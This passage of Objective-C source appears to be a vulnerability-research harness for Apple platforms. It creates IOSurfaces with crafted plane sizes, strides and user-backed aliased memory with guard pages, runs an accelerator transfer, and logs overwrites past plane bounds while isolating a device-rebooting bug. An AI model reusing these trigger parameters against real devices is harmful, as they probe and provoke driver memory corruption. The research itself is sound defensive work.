                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, upCases[ci].allocSz);
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, upCases[ci].allocSz);
            }
            if (src512) CFRelease(src512);
        } else if (self.mode == KPRebootIsolationModeAutoX420_MaxDestWidthAndAlias) {
            NSDictionary *bgra512Props = @{
                (__bridge NSString *)kIOSurfaceWidth: @512,
                (__bridge NSString *)kIOSurfaceHeight: @64,
                (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
            };
            IOSurfaceRef src512 = IOSurfaceCreate((__bridge CFDictionaryRef)bgra512Props);
            if (src512 && IOSurfaceLock(src512, 0, NULL) == KERN_SUCCESS) {
                void *sb = IOSurfaceGetBaseAddress(src512);
                size_t sSz = IOSurfaceGetAllocSize(src512);
                if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                IOSurfaceUnlock(src512, 0, NULL);
            }
            NSDictionary *bgra1024Props = @{
                (__bridge NSString *)kIOSurfaceWidth: @1024,
                (__bridge NSString *)kIOSurfaceHeight: @64,
                (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
            };
            IOSurfaceRef src1024 = IOSurfaceCreate((__bridge CFDictionaryRef)bgra1024Props);
            if (src1024 && IOSurfaceLock(src1024, 0, NULL) == KERN_SUCCESS) {
                void *sb = IOSurfaceGetBaseAddress(src1024);
                size_t sSz = IOSurfaceGetAllocSize(src1024);
                if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                IOSurfaceUnlock(src1024, 0, NULL);
            }
            struct KPMaxDestCase {
                const char *tag;
                BOOL useSrc1024;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useAliasProt;
                size_t protOff;
            };
            static const struct KPMaxDestCase mdCases[6] = {
                { "s1024_w4160_b4160", YES, 4160, 16, 4160,  66560, 131072, 33280, 196608, NO,  0 },
                { "s1024_w4608_b4608", YES, 4608, 16, 4608,  73728, 131072, 36864, 196608, NO,  0 },
                { "s1024_w8192_b8192", YES, 8192, 16, 8192, 131072, 262144, 65536, 393216, NO,  0 },
                { "s512_w513_b514",    NO,   513, 16,  514,   8224,  16384,  4112,  32768, NO,  0 },
                { "s512_w512_b512_h32",NO,   512, 32,  512,  16384,  32768,  8192,  65536, NO,  0 },
                { "u512_w4096_pg8",    NO,  4096, 16, 4096,  65536,  98304, 32768, 147456, YES, 131072 }
            };
            for (size_t ci = 0; ci < sizeof(mdCases) / sizeof(mdCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", mdCases[ci].tag]];
                IOSurfaceRef curSrc = mdCases[ci].useSrc1024 ? src1024 : src512;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", mdCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                vm_address_t uPtr = 0, aliasPtr = 0;
                kern_return_t rmKr = (kern_return_t)0xe00002c7, protKr = (kern_return_t)0xe00002c7;
                if (mdCases[ci].useAliasProt) {
                    if (vm_allocate(mach_task_self(), &uPtr, mdCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, mdCases[ci].allocSz);
                        vm_prot_t curP = 0, maxP = 0;
                        rmKr = vm_remap(mach_task_self(), &aliasPtr, mdCases[ci].allocSz, 0,
                                        VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                        mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                    }
                }
                NSMutableDictionary *mdProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(mdCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(mdCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(mdCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(mdCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(mdCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(mdCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(mdCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(mdCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(mdCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(mdCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(mdCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(mdCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    mdProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef mdSurf = IOSurfaceCreate((__bridge CFDictionaryRef)mdProps);
                if (mdSurf) {
                    size_t mdSz = IOSurfaceGetAllocSize(mdSurf);
                    size_t mdPl = IOSurfaceGetPlaneCount(mdSurf);
                    if (!uPtr && IOSurfaceLock(mdSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(mdSurf);
                        if (wb && mdSz > 0) memset(wb, 0x11, mdSz);
                        IOSurfaceUnlock(mdSurf, 0, NULL);
                    }
                    if (mdCases[ci].useAliasProt && uPtr && mdCases[ci].protOff + 16384 <= mdCases[ci].allocSz) {
                        protKr = vm_protect(mach_task_self(), uPtr + mdCases[ci].protOff, 16384, FALSE, VM_PROT_NONE);
                    }
                    kern_return_t mdKr = (kern_return_t)0xe00002c7;
                    @try {
                        mdKr = fTransfer(accel, curSrc, mdSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; mdKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    size_t ovrNon11 = 0;
                    if (mdCases[ci].useAliasProt) {
                        if (aliasPtr && rmKr == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:mdCases[ci].allocSz];
                            for (size_t ti = mdCases[ci].p0Sz; ti < mdCases[ci].p0Sz + 16 && ti < mdCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                            size_t p1End = mdCases[ci].p1Off + mdCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < mdCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            for (size_t ti = mdCases[ci].protOff; ti < mdCases[ci].protOff + 16384 && ti < mdCases[ci].allocSz; ti++) {
                                if (ab[ti] != 0x11) ovrNon11++;
                            }
                        }
                    } else if (IOSurfaceLock(mdSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(mdSurf);
                        if (wb && mdSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:mdSz];
                            for (size_t ti = mdCases[ci].p0Sz; ti < mdCases[ci].p0Sz + 16 && ti < mdSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = mdCases[ci].p1Off + mdCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < mdSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(mdSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *mdLine = mdCases[ci].useAliasProt
                        ? [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x rm=0x%x prot=0x%x ovrPg=%zu runs=[%@] p0Tail=%@ p1Tail=%@",
                           mdCases[ci].tag, mdSz, mdPl, (unsigned)mdKr, (unsigned)rmKr, (unsigned)protKr, ovrNon11,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail]
                        : [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                           mdCases[ci].tag, mdSz, mdPl, (unsigned)mdKr,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:mdLine];
                    [report appendFormat:@"%@\n", mdLine];
                    CFRelease(mdSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", mdCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (mdCases[ci].useAliasProt && uPtr && protKr == KERN_SUCCESS) {
                    vm_protect(mach_task_self(), uPtr + mdCases[ci].protOff, 16384, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, mdCases[ci].allocSz);
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, mdCases[ci].allocSz);
            }
            if (src1024) CFRelease(src1024);
            if (src512) CFRelease(src512);
        } else if (self.mode == KPRebootIsolationModeAutoX420_UpperDestAndMinHeight) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src1024 = makeBgraSrc(1024, 64);
            IOSurfaceRef src2048 = makeBgraSrc(2048, 64);
            IOSurfaceRef src4096 = makeBgraSrc(4096, 64);
            struct KPUpperDestCase {
                const char *tag;
                int srcKind; // 0=1024, 1=2048, 2=4096
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useAliasProt;
                size_t protOff;
                size_t protLen;
            };
            static const struct KPUpperDestCase udCases[6] = {
                { "s2048_w12288_b12288", 1, 12288, 16, 12288, 196608,  393216,  98304,  589824, NO,  0,      0 },
                { "s2048_w16384_b16384", 1, 16384, 16, 16384, 262144,  524288, 131072,  786432, NO,  0,      0 },
                { "s4096_w16400_b16400", 2, 16400, 16, 16400, 262400,  524288, 131200,  786432, NO,  0,      0 },
                { "s4096_w32768_b32768", 2, 32768, 16, 32768, 524288, 1048576, 262144, 1572864, NO,  0,      0 },
                { "s1024_w8192_h2",      0,  8192,  2,  8192,  16384,   32768,   8192,   49152, NO,  0,      0 },
                { "u1024_w8192_pg16",    0,  8192, 16,  8192, 131072,  196608,  65536,  294912, YES, 262144, 16384 }
            };
            for (size_t ci = 0; ci < sizeof(udCases) / sizeof(udCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", udCases[ci].tag]];
                IOSurfaceRef curSrc = (udCases[ci].srcKind == 2) ? src4096 : ((udCases[ci].srcKind == 1) ? src2048 : src1024);
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", udCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                vm_address_t uPtr = 0, aliasPtr = 0;
                kern_return_t rmKr = (kern_return_t)0xe00002c7, protKr = (kern_return_t)0xe00002c7;
                if (udCases[ci].useAliasProt) {
                    if (vm_allocate(mach_task_self(), &uPtr, udCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, udCases[ci].allocSz);
                        vm_prot_t curP = 0, maxP = 0;
                        rmKr = vm_remap(mach_task_self(), &aliasPtr, udCases[ci].allocSz, 0,
                                        VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                        mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                    }
                }
                NSMutableDictionary *udProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(udCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(udCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(udCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(udCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(udCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(udCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(udCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(udCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(udCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(udCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(udCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(udCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    udProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef udSurf = IOSurfaceCreate((__bridge CFDictionaryRef)udProps);
                if (udSurf) {
                    size_t udSz = IOSurfaceGetAllocSize(udSurf);
                    size_t udPl = IOSurfaceGetPlaneCount(udSurf);
                    if (!uPtr && IOSurfaceLock(udSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(udSurf);
                        if (wb && udSz > 0) memset(wb, 0x11, udSz);
                        IOSurfaceUnlock(udSurf, 0, NULL);
                    }
                    if (udCases[ci].useAliasProt && uPtr && udCases[ci].protOff + udCases[ci].protLen <= udCases[ci].allocSz) {
                        protKr = vm_protect(mach_task_self(), uPtr + udCases[ci].protOff, udCases[ci].protLen, FALSE, VM_PROT_NONE);
                    }
                    kern_return_t udKr = (kern_return_t)0xe00002c7;
                    @try {
                        udKr = fTransfer(accel, curSrc, udSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; udKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    size_t ovrNon11 = 0;
                    if (udCases[ci].useAliasProt) {
                        if (aliasPtr && rmKr == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:udCases[ci].allocSz];
                            for (size_t ti = udCases[ci].p0Sz; ti < udCases[ci].p0Sz + 16 && ti < udCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                            size_t p1End = udCases[ci].p1Off + udCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < udCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            for (size_t ti = udCases[ci].protOff; ti < udCases[ci].protOff + udCases[ci].protLen && ti < udCases[ci].allocSz; ti++) {
                                if (ab[ti] != 0x11) ovrNon11++;
                            }
                        }
                    } else if (IOSurfaceLock(udSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(udSurf);
                        if (wb && udSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:udSz];
                            for (size_t ti = udCases[ci].p0Sz; ti < udCases[ci].p0Sz + 16 && ti < udSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = udCases[ci].p1Off + udCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < udSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(udSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *udLine = udCases[ci].useAliasProt
                        ? [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x rm=0x%x prot=0x%x ovrPg=%zu runs=[%@] p0Tail=%@ p1Tail=%@",
                           udCases[ci].tag, udSz, udPl, (unsigned)udKr, (unsigned)rmKr, (unsigned)protKr, ovrNon11,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail]
                        : [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                           udCases[ci].tag, udSz, udPl, (unsigned)udKr,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:udLine];
                    [report appendFormat:@"%@\n", udLine];
                    CFRelease(udSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", udCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (udCases[ci].useAliasProt && uPtr && protKr == KERN_SUCCESS) {
                    vm_protect(mach_task_self(), uPtr + udCases[ci].protOff, udCases[ci].protLen, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, udCases[ci].allocSz);
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, udCases[ci].allocSz);
            }
            if (src4096) CFRelease(src4096);
            if (src2048) CFRelease(src2048);
            if (src1024) CFRelease(src1024);
        } else if (self.mode == KPRebootIsolationModeAutoX420_MinHeightAndUpperCutoff) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src1024 = makeBgraSrc(1024, 64);
            IOSurfaceRef src4096 = makeBgraSrc(4096, 64);
            struct KPMinHCutoffCase {
                const char *tag;
                int srcKind; // 0=1024, 1=4096
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useAliasProt;
                size_t protOff;
                size_t protLen;
            };
            static const struct KPMinHCutoffCase mcCases[6] = {
                { "s1024_w8192_h4",      0,  8192,  4,  8192,  32768,   65536,  16384,   98304, NO,  0,      0 },
                { "s1024_w8192_h6",      0,  8192,  6,  8192,  49152,   98304,  24576,  147456, NO,  0,      0 },
                { "s1024_w8192_h8",      0,  8192,  8,  8192,  65536,  131072,  32768,  196608, NO,  0,      0 },
                { "s4096_w40960_b40960", 1, 40960, 16, 40960, 655360, 1310720, 327680, 1966080, NO,  0,      0 },
                { "s4096_w65536_b65536", 1, 65536, 16, 65536, 1048576, 2097152, 524288, 3145728, NO, 0,      0 },
                { "u1024_w8192_h8_pg",   0,  8192,  8,  8192,  65536,   98304,  32768,  147456, YES, 131072, 16384 }
            };
            for (size_t ci = 0; ci < sizeof(mcCases) / sizeof(mcCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", mcCases[ci].tag]];
                IOSurfaceRef curSrc = (mcCases[ci].srcKind == 1) ? src4096 : src1024;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", mcCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                vm_address_t uPtr = 0, aliasPtr = 0;
                kern_return_t rmKr = (kern_return_t)0xe00002c7, protKr = (kern_return_t)0xe00002c7;
                if (mcCases[ci].useAliasProt) {
                    if (vm_allocate(mach_task_self(), &uPtr, mcCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, mcCases[ci].allocSz);
                        vm_prot_t curP = 0, maxP = 0;
                        rmKr = vm_remap(mach_task_self(), &aliasPtr, mcCases[ci].allocSz, 0,
                                        VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                        mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                    }
                }
                NSMutableDictionary *mcProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(mcCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(mcCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(mcCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(mcCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(mcCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(mcCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(mcCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(mcCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(mcCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(mcCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(mcCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(mcCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    mcProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef mcSurf = IOSurfaceCreate((__bridge CFDictionaryRef)mcProps);
                if (mcSurf) {
                    size_t mcSz = IOSurfaceGetAllocSize(mcSurf);
                    size_t mcPl = IOSurfaceGetPlaneCount(mcSurf);
                    if (!uPtr && IOSurfaceLock(mcSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(mcSurf);
                        if (wb && mcSz > 0) memset(wb, 0x11, mcSz);
                        IOSurfaceUnlock(mcSurf, 0, NULL);
                    }
                    if (mcCases[ci].useAliasProt && uPtr && mcCases[ci].protOff + mcCases[ci].protLen <= mcCases[ci].allocSz) {
                        protKr = vm_protect(mach_task_self(), uPtr + mcCases[ci].protOff, mcCases[ci].protLen, FALSE, VM_PROT_NONE);
                    }
                    kern_return_t mcKr = (kern_return_t)0xe00002c7;
                    @try {
                        mcKr = fTransfer(accel, curSrc, mcSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; mcKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    size_t ovrNon11 = 0;
                    if (mcCases[ci].useAliasProt) {
                        if (aliasPtr && rmKr == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:mcCases[ci].allocSz];
                            for (size_t ti = mcCases[ci].p0Sz; ti < mcCases[ci].p0Sz + 16 && ti < mcCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                            size_t p1End = mcCases[ci].p1Off + mcCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < mcCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            for (size_t ti = mcCases[ci].protOff; ti < mcCases[ci].protOff + mcCases[ci].protLen && ti < mcCases[ci].allocSz; ti++) {
                                if (ab[ti] != 0x11) ovrNon11++;
                            }
                        }
                    } else if (IOSurfaceLock(mcSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(mcSurf);
                        if (wb && mcSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:mcSz];
                            for (size_t ti = mcCases[ci].p0Sz; ti < mcCases[ci].p0Sz + 16 && ti < mcSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = mcCases[ci].p1Off + mcCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < mcSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(mcSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *mcLine = mcCases[ci].useAliasProt
                        ? [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x rm=0x%x prot=0x%x ovrPg=%zu runs=[%@] p0Tail=%@ p1Tail=%@",
                           mcCases[ci].tag, mcSz, mcPl, (unsigned)mcKr, (unsigned)rmKr, (unsigned)protKr, ovrNon11,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail]
                        : [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                           mcCases[ci].tag, mcSz, mcPl, (unsigned)mcKr,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:mcLine];
                    [report appendFormat:@"%@\n", mcLine];
                    CFRelease(mcSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", mcCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (mcCases[ci].useAliasProt && uPtr && protKr == KERN_SUCCESS) {
                    vm_protect(mach_task_self(), uPtr + mcCases[ci].protOff, mcCases[ci].protLen, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, mcCases[ci].allocSz);
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, mcCases[ci].allocSz);
            }
            if (src4096) CFRelease(src4096);
            if (src1024) CFRelease(src1024);
        } else if (self.mode == KPRebootIsolationModeAutoX420_HeightFloorAndMaxWidth) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src1024 = makeBgraSrc(1024, 64);
            IOSurfaceRef src1024x16 = makeBgraSrc(1024, 16);
            IOSurfaceRef src4096 = makeBgraSrc(4096, 64);
            IOSurfaceRef src8192 = makeBgraSrc(8192, 64);
            struct KPHFloorMaxWCase {
                const char *tag;
                int srcKind; // 0=1024x64, 1=1024x16, 2=4096x64, 3=8192x64
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useAliasProt;
                size_t protOff;
                size_t protLen;
            };
            static const struct KPHFloorMaxWCase hfCases[6] = {
                { "s1024_w8192_h10",     0,  8192, 10,  8192,  81920,  163840,  40960,  245760, NO,       0,     0 },
                { "s1024_w8192_h12",     0,  8192, 12,  8192,  98304,  196608,  49152,  294912, NO,       0,     0 },
                { "s1024_w8192_h14",     0,  8192, 14,  8192, 114688,  229376,  57344,  344064, NO,       0,     0 },
                { "s1024x16_w8192_h8",   1,  8192,  8,  8192,  65536,  131072,  32768,  196608, NO,       0,     0 },
                { "s8192_w36864_b36864", 3, 36864, 16, 36864, 589824, 1179648, 294912, 1769472, NO,       0,     0 },
                { "u4096_w32768_pg",     2, 32768, 16, 32768, 524288, 1048576, 262144, 1572864, YES, 1310720, 32768 }
            };
            for (size_t ci = 0; ci < sizeof(hfCases) / sizeof(hfCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", hfCases[ci].tag]];
                IOSurfaceRef curSrc = nil;
                if (hfCases[ci].srcKind == 3) curSrc = src8192;
                else if (hfCases[ci].srcKind == 2) curSrc = src4096;
